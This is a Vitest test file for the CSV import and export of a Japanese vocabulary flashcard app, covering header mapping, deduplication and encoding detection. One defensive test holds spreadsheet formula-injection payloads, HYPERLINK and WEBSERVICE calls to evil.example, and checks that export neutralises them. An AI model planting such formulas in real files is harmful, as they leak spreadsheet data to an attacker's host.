import { describe, it, expect } from 'vitest'
import {
  parseCsv, autoMapHeaders, mapRows, noteKey, dedupeRows, exportCsv, findDuplicateNote, decodeCsvBytes, encodingNote, skipTitles, columnExamples,
} from '../src/lib/csv'
import type { NoteRecord } from '../shared/types'

// 沒有例句欄的對應
const NO_EXAMPLE = { example: null, exampleTranslation: null }

const VOCAB_SAMPLE = `id,漢字,拼音,中文翻譯
0001,たった今,たったいま,剛才
0473,空く,すく,空、不擁擠
0779,空く,あく,空出、空著
0002,引用,いんよう,"引用,引述"`

describe('parseCsv', () => {
  it('解析含引號逗號的列並略過空行', () => {
    const rows = parseCsv(VOCAB_SAMPLE)
    expect(rows).toHaveLength(5)
    expect(rows[4][3]).toBe('引用,引述')
  })
})

describe('表頭上面的標題', () => {
  const header = ['單字', '讀音', '意思'], word = ['切符', 'きっぷ', '車票']
  it('底下幾列就有表頭的才拿掉;沒有的話每一列都留著,可能是缺了意思的字', () => {
    expect(skipTitles([['N5 單字表'], ['', '更新：', '3月4日'], header, word])).toEqual([header, word])
    expect(skipTitles([header, word])).toEqual([header, word])
    expect(skipTitles([['食べる', '', ''], word])).toEqual([['食べる', '', ''], word])
    // 中間又出現一次表頭(好幾課接在一起)不能把前面的字丟掉
    const joined = [word, word, word, word, word, word, header, word]
    expect(skipTitles(joined)).toBe(joined)
    expect(skipTitles([])).toEqual([])
  })
  it('欄位的例子:那一欄上面空著就往下找,寬度看最寬的那一列', () => {
    expect(columnExamples([['N5 單字表'], word, ['荷物', 'にもつ', '行李', '1']])).toEqual(['N5 單字表', 'きっぷ', '車票', '1'])
    expect(columnExamples([['a', ' '], ['b', '']])).toEqual(['a', ''])
    expect(columnExamples([])).toEqual([])
  })
})

describe('autoMapHeaders', () => {
  it('認得 vocab.csv 表頭並忽略 id 欄', () => {
    expect(autoMapHeaders(['id', '漢字', '拼音', '中文翻譯'])).toEqual({ expression: 1, reading: 2, meaning: 3, accent: null, ...NO_EXAMPLE })
  })
  it('認得 front/back 表頭(無讀音無重音)', () => {
    expect(autoMapHeaders(['front', 'back'])).toEqual({ expression: 0, reading: null, meaning: 1, accent: null, ...NO_EXAMPLE })
  })
  it('認得重音欄', () => {
    expect(autoMapHeaders(['漢字', '讀音', '意思', '重音'])).toEqual({ expression: 0, reading: 1, meaning: 2, accent: 3, ...NO_EXAMPLE })
  })
  it('認不得時回傳 null(首列是資料而非表頭)', () => {
    expect(autoMapHeaders(['0001', 'たった今', 'たったいま', '剛才'])).toBeNull()
  })
  // Anki 匯出與日文教材最常見的表頭;apkg 匯入認得,CSV 卻不認得 —— 兩邊要一致
  it('認得日文表頭 単語/読み/意味/アクセント', () => {
    expect(autoMapHeaders(['単語', '読み', '意味', 'アクセント'])).toEqual({ expression: 0, reading: 1, meaning: 2, accent: 3, ...NO_EXAMPLE })
  })
  it('認得例句與例句翻譯欄;表頭裡的空白、底線不影響', () => {
    expect(autoMapHeaders(['單字', '讀音', '意思', '例句', '例句翻譯']))
      .toEqual({ expression: 0, reading: 1, meaning: 2, accent: null, example: 3, exampleTranslation: 4 })
    expect(autoMapHeaders(['Word', 'Meaning', 'Example Sentence', 'sentence_translation']))
      .toEqual({ expression: 0, reading: null, meaning: 1, accent: null, example: 2, exampleTranslation: 3 })
  })
  it('認得台灣、日本常見的寫法:日文/読み方/中文意思', () => {
    expect(autoMapHeaders(['日文', '假名', '中文'])).toEqual({ expression: 0, reading: 1, meaning: 2, accent: null, ...NO_EXAMPLE })
    expect(autoMapHeaders(['日本語', '読み方', '中国語'])).toEqual({ expression: 0, reading: 1, meaning: 2, accent: null, ...NO_EXAMPLE })
    expect(autoMapHeaders(['No.', '單字：', '讀音：', '中文意思：'])).toEqual({ expression: 1, reading: 2, meaning: 3, accent: null, ...NO_EXAMPLE })
  })
  it('括號裡的補充不影響;「例句（中文）」是例句的翻譯,不是例句', () => {
    expect(autoMapHeaders(['單字（日文）', '讀音(假名)', '意思（中文）', '例句（日文）', '例句（中文）']))
      .toEqual({ expression: 0, reading: 1, meaning: 2, accent: null, example: 3, exampleTranslation: 4 })
  })
  it('第一列是資料時不會被當成表頭', () => {
    for (const row of [['日本語', 'にほんご', '日文'], ['言葉', 'ことば', '詞語'], ['意味', 'いみ', '意思'], ['発音', 'はつおん', '發音']]) {
      expect(autoMapHeaders(row)).toBeNull()
    }
  })
  it('認得語彙/訳 這類 apkg 常見表頭', () => {
    expect(autoMapHeaders(['語彙', 'よみ', '訳'])).toEqual({ expression: 0, reading: 1, meaning: 2, accent: null, ...NO_EXAMPLE })
  })
})

describe('mapRows', () => {
  it('依 mapping 取值、修剪空白、丟掉缺單字或缺意思的列', () => {
    const rows = [
      ['1', ' 犬 ', 'いぬ', ' 狗 '],
      ['2', '', 'x', 'y'],
      ['3', 'z', 'w', ''],
    ]
    expect(mapRows(rows, { expression: 1, reading: 2, meaning: 3, accent: null, ...NO_EXAMPLE })).toEqual([
      { expression: '犬', reading: 'いぬ', meaning: '狗', accent: '', example: '' },
    ])
  })
  it('mapping.reading 為 null 時讀音為空字串', () => {
    expect(mapRows([['a', 'b']], { expression: 0, reading: null, meaning: 1, accent: null, ...NO_EXAMPLE })).toEqual([
      { expression: 'a', reading: '', meaning: 'b', accent: '', example: '' },
    ])
  })
  it('重音欄的全形數字與頓號先統一成 0,2', () => {
    expect(mapRows([['犬', 'いぬ', '狗', '０、２']], { expression: 0, reading: 1, meaning: 2, accent: 3, ...NO_EXAMPLE }))
      .toEqual([{ expression: '犬', reading: 'いぬ', meaning: '狗', accent: '0,2', example: '' }])
  })
  it('讀取重音欄;不合法值清成空字串', () => {
    const rows = [['犬', 'いぬ', '狗', '1'], ['猫', 'ねこ', '貓', 'bad']]
    expect(mapRows(rows, { expression: 0, reading: 1, meaning: 2, accent: 3, ...NO_EXAMPLE })).toEqual([
      { expression: '犬', reading: 'いぬ', meaning: '狗', accent: '1', example: '' },
      { expression: '猫', reading: 'ねこ', meaning: '貓', accent: '', example: '' },
    ])
  })
})

describe('例句欄', () => {
  const m = { expression: 0, reading: null, meaning: 1, accent: null, example: 2, exampleTranslation: 3 }

  it('例句和翻譯接成一段:日文一行、翻譯一行;只有一邊或都空著也可以', () => {
    const rows = [
      ['犬', '狗', ' 犬が走る。 ', '狗在跑。'], ['猫', '貓', '猫がいる。', ''], ['鳥', '鳥', '', '有鳥。'], ['魚', '魚'],
    ]
    expect(mapRows(rows, m).map((r) => r.example)).toEqual(['犬が走る。\n狗在跑。', '猫がいる。', '有鳥。', ''])
  })

  it('一格裡面本來就有好幾行:每行修剪、空行去掉', () => {
    expect(mapRows([['犬', '狗', '犬が走る。\r\n\r\n 狗在跑。 ', '']], m)[0].example).toBe('犬が走る。\n狗在跑。')
  })

  it('匯出再匯入,例句(含換行與逗號)原封不動', () => {
    const note = {
      id: '1', deck_id: 'd', expression: '犬', reading: 'いぬ', meaning: '狗', accent: '2', example: '「犬,猫」がいる。\n有狗,也有貓。',
      reversed: 0, updated_at: 0, deleted: 0,
    } satisfies NoteRecord
    const rows = parseCsv(exportCsv([note]))
    expect(mapRows(rows.slice(1), autoMapHeaders(rows[0])!))
      .toEqual([{ expression: '犬', reading: 'いぬ', meaning: '狗', accent: '2', example: note.example }])
  })
})

describe('dedupeRows', () => {
  it('同字不同讀音不算重複(空く/すく vs 空く/あく)', () => {
    const rows = [
      { expression: '空く', reading: 'すく', meaning: '空、不擁擠', accent: '', example: '' },
      { expression: '空く', reading: 'あく', meaning: '空出、空著', accent: '', example: '' },
    ]
    const { toImport, skipped } = dedupeRows(rows, new Set())
    expect(toImport).toHaveLength(2)
    expect(skipped).toHaveLength(0)
  })
  it('檔案內重複與既有資料重複都會被跳過', () => {
    const rows = [
      { expression: '開く', reading: 'ひらく', meaning: '打開', accent: '', example: '' },
      { expression: '開く', reading: 'ひらく', meaning: '開辦', accent: '', example: '' },
      { expression: '犬', reading: 'いぬ', meaning: '狗', accent: '', example: '' },
    ]
    const existing = new Set([noteKey('犬', 'いぬ')])
    const { toImport, skipped } = dedupeRows(rows, existing)
    expect(toImport).toEqual([rows[0]])
    expect(skipped).toEqual([rows[1], rows[2]])
  })
})

describe('exportCsv', () => {
  it('輸出 單字,讀音,意思,重音,例句 表頭並跳過墓碑', () => {
    const notes = [
      { id: '1', deck_id: 'd', expression: '犬', reading: 'いぬ', meaning: '狗', accent: '2', example: '', reversed: 0, updated_at: 0, deleted: 0 },
      { id: '2', deck_id: 'd', expression: '猫', reading: 'ねこ', meaning: '貓', accent: '', example: '', reversed: 0, updated_at: 0, deleted: 1 },
    ] satisfies NoteRecord[]
    const csv = exportCsv(notes)
    // 開頭有 BOM(給 Excel 認 UTF-8),自己的匯入照樣讀得懂
    expect(csv.startsWith('\uFEFF')).toBe(true)
    expect(csv.split('\n')[0]).toBe('\uFEFF單字,讀音,意思,重音,例句')
    expect(parseCsv(csv)[0]).toEqual(['單字', '讀音', '意思', '重音', '例句'])
    expect(csv).toContain('犬,いぬ,狗,2')
    expect(csv).not.toContain('猫')
  })

  it('照加進來的先後,不是資料庫裡隨機的 id 順序', () => {
    const note = (id: string, expression: string, updated_at: number) => (
      { id, deck_id: 'd', expression, reading: '', meaning: 'm', accent: '', example: '', reversed: 0, updated_at, deleted: 0 } satisfies NoteRecord)
    const notes = [note('a', '三', 3), note('b', '一', 1), note('c', '二', 2)]
    expect(parseCsv(exportCsv(notes)).slice(1).map((r) => r[0])).toEqual(['一', '二', '三'])
    expect(notes.map((n) => n.expression)).toEqual(['三', '一', '二']) // 不動到畫面上那一份
  })
})

describe('匯出的檔案用試算表打開', () => {
  const note = (expression: string, meaning: string, example = '') => (
    { id: expression, deck_id: 'd', expression, reading: '', meaning, accent: '', example, reversed: 0, updated_at: 0, deleted: 0 } satisfies NoteRecord)
  const notes = [
    note('-さん', '先生、小姐'),
    note('＋α', '再加一點'),
    // 藏在分享牌組裡的公式,包括後面還有第二行的
    note('犬', '=HYPERLINK("https://evil.example/?x="&A1,"點我")', '=WEBSERVICE("https://evil.example")\n第二行'),
    // 本來就有引號的,不能被當成是匯出時加的
    note("'-ing' 形", "'=' 等號"),
    note("it's", '一般的字不動'),
  ]

  it('沒有一格會被當成公式', () => {
    // 照 RFC 4180 自己拆,不經過會還原的 parseCsv
    const cells = exportCsv(notes).slice(1).match(/"(?:[^"]|"")*"|[^,\n]+/g)!.map((c) => c.replace(/^"|"$/g, '').replaceAll('""', '"'))
    expect(cells).toContain("'-さん")
    expect(cells).toContain('\'=HYPERLINK("https://evil.example/?x="&A1,"點我")')
    expect(cells.filter((c) => /^[=+\-@\t\r＝＋－＠]/.test(c))).toEqual([])
    expect(cells).toContain("it's")
  })

  it('再匯入進來,內容和原本一樣', () => {
    const rows = parseCsv(exportCsv(notes))
    expect(mapRows(rows.slice(1), autoMapHeaders(rows[0])!).map((r) => [r.expression, r.meaning, r.example]))
      .toEqual(notes.map((n) => [n.expression, n.meaning, n.example]))
  })

  it('別人的檔案開頭的引號不動', () => {
    expect(parseCsv("單字,意思\n'-ing' 形,現在分詞")[1]).toEqual(["'-ing' 形", '現在分詞'])
  })
})

describe('decodeCsvBytes', () => {
  it('UTF-8 照讀;Excel 存的 Big5 自動認出來', () => {
    const utf8 = new TextEncoder().encode('單字,意思\n犬,狗\n')
    expect(decodeCsvBytes(utf8)).toEqual({ text: '單字,意思\n犬,狗\n', encoding: 'utf-8' })
    // 「單字,意思」的 Big5:B3E6 A672 2C B74E AB E4
    const big5 = new Uint8Array([0xb3, 0xe6, 0xa6, 0x72, 0x2c, 0xb7, 0x4e, 0xab, 0xe4])
    expect(decodeCsvBytes(big5)).toEqual({ text: '單字,意思', encoding: 'big5' })
  })

  it('開頭有 BOM 的 UTF-16(Excel 的「Unicode 文字」)照 BOM 解,表頭認得出來', () => {
    const text = '單字\t意思\n犬\t狗\n'
    const le = new Uint8Array(2 + text.length * 2)
    le.set([0xff, 0xfe])
    const be = new Uint8Array(2 + text.length * 2)
    be.set([0xfe, 0xff])
    for (let i = 0; i < text.length; i++) {
      const c = text.charCodeAt(i)
      le[2 + i * 2] = c & 0xff; le[3 + i * 2] = c >> 8
      be[2 + i * 2] = c >> 8; be[3 + i * 2] = c & 0xff
    }
    expect(decodeCsvBytes(le)).toEqual({ text, encoding: 'utf-16le' })
    expect(decodeCsvBytes(be)).toEqual({ text, encoding: 'utf-16be' })
    expect(autoMapHeaders(parseCsv(decodeCsvBytes(le).text)[0])).not.toBeNull()
  })

  it('哪一種都解不開就照實說,不假裝是 UTF-8', () => {
    const junk = new Uint8Array([0xc3, 0x28, 0xa0, 0xa1, 0xff, 0x80, 0x81])
    expect(decodeCsvBytes(junk).encoding).toBe('unknown')
    expect(encodingNote('unknown')).toMatch(/亂碼/)
    expect(encodingNote('utf-8')).toBe('')
    expect(encodingNote('utf-16le')).toMatch(/UTF-16/)
  })
})

describe('parseCsv:Excel 留下的空白列', () => {
  it('只有逗號或空白的列不算一列', () => {
    expect(parseCsv('單字,意思\n犬,狗\n,,\n  \n , \n猫,貓\n,,\n')).toEqual([['單字', '意思'], ['犬', '狗'], ['猫', '貓']])
  })

  it('表格中間夾著幾萬列空白(在很下面打過一個字):不會卡住', () => {
    const start = performance.now()
    expect(parseCsv(`單字\t意思\r\n犬\t狗\r\n${'\t\r\n'.repeat(20_000)}猫\t貓\r\n\t\r\n`)).toEqual([['單字', '意思'], ['犬', '狗'], ['猫', '貓']])
    expect(performance.now() - start).toBeLessThan(2000)
  }, 60_000)

  it('開頭好幾列空白、開頭引號前的空格、結尾引號後的空格:照樣解得對', () => {
    const tsv = '\n'.repeat(12) + '\t\t\n' + '單字\t讀音\t意思\n犬\tいぬ\t狗\n'
    const rows = parseCsv(tsv)
    expect(rows[0]).toEqual(['單字', '讀音', '意思'])
    expect(autoMapHeaders(rows[0])).not.toBeNull()
    expect(parseCsv('  "單字","意思"\n犬,狗\n')[0]).toEqual(['單字', '意思'])
    expect(parseCsv('單字,意思\n引用,"引用,引述"  ')[1]).toEqual(['引用', '引用,引述'])
  })

  it('兩欄的 tab 分隔、最後一格空著:最後那個 tab 不會被吃掉(不然猜不出是 tab 分隔,一個字都匯不進來)', () => {
    const rows = parseCsv('單字\t意思\r\n勉強\t讀書\r\n先生\t老師\r\n宿題\t\r\n')
    expect(rows[0]).toEqual(['單字', '意思'])
    expect(rows[3]).toEqual(['宿題', ''])
    expect(parseCsv('單字\t意思\n犬\t狗\n鳥\t\n')[0]).toEqual(['單字', '意思'])
  })

  it('tab 分隔、第一格空著的表頭不會少一欄(Excel 的「Unicode 文字」)', () => {
    const tsv = '\t單字\t讀音\t意思\r\n1\t犬\tいぬ\t狗\r\n2\t猫\tねこ\t貓\r\n'
    const le = new Uint8Array([0xff, 0xfe, ...Array.from(tsv).flatMap((ch) => [ch.charCodeAt(0) & 0xff, ch.charCodeAt(0) >> 8])])
    const rows = parseCsv(decodeCsvBytes(le).text)
    expect(rows.map((r) => r.length)).toEqual([4, 4, 4])
    const mapping = autoMapHeaders(rows[0])
    expect(mapping).not.toBeNull()
    expect(mapRows(rows.slice(1), mapping!)[0]).toMatchObject({ expression: '犬', reading: 'いぬ', meaning: '狗' })
  })
})

describe('findDuplicateNote', () => {
  const n = (id: string, expression: string, reading: string, deleted: 0 | 1 = 0) => ({ id, expression, reading, deleted })
  const notes = [n('a', '試験', 'しけん'), n('b', '犬', ''), n('c', '猫', 'ねこ', 1)]

  it('單字+讀音相同(修剪空白後)就是重複', () => {
    expect(findDuplicateNote(notes, ' 試験 ', 'しけん ')?.id).toBe('a')
    expect(findDuplicateNote(notes, '犬', '')?.id).toBe('b')
  })

  it('excludeId 只排除自己:同一個字還有另一筆時照樣找得到', () => {
    expect(findDuplicateNote(notes, '試験', 'しけん', 'b')?.id).toBe('a')
    const twins = [n('a', '試験', 'しけん'), n('x', '試験', 'しけん')]
    expect(findDuplicateNote(twins, '試験', 'しけん', 'a')?.id).toBe('x')
  })

  it('讀音不同、已刪除的、或是自己,都不算', () => {
    expect(findDuplicateNote(notes, '試験', 'しけんかん')).toBeUndefined()
    expect(findDuplicateNote(notes, '猫', 'ねこ')).toBeUndefined()
    expect(findDuplicateNote(notes, '試験', 'しけん', 'a')).toBeUndefined()
  })
})

describe('超長的欄位', () => {
  it('任何一格超過 2 萬字的列不匯入(多半是少了一個引號、後面整份被當成同一格;伺服器也存不下)', () => {
    const rows = [['犬', 'いぬ', '狗'], ['猫', 'ねこ', '貓'.repeat(20_001)], ['鳥', 'とり', '鳥'.repeat(20_000)], ['魚', 'うお', '魚', 'あ'.repeat(20_001)]]
    const out = mapRows(rows, { expression: 0, reading: 1, meaning: 2, accent: null, example: 3, exampleTranslation: null })
    expect(out.map((r) => r.expression)).toEqual(['犬', '鳥'])
  })
})
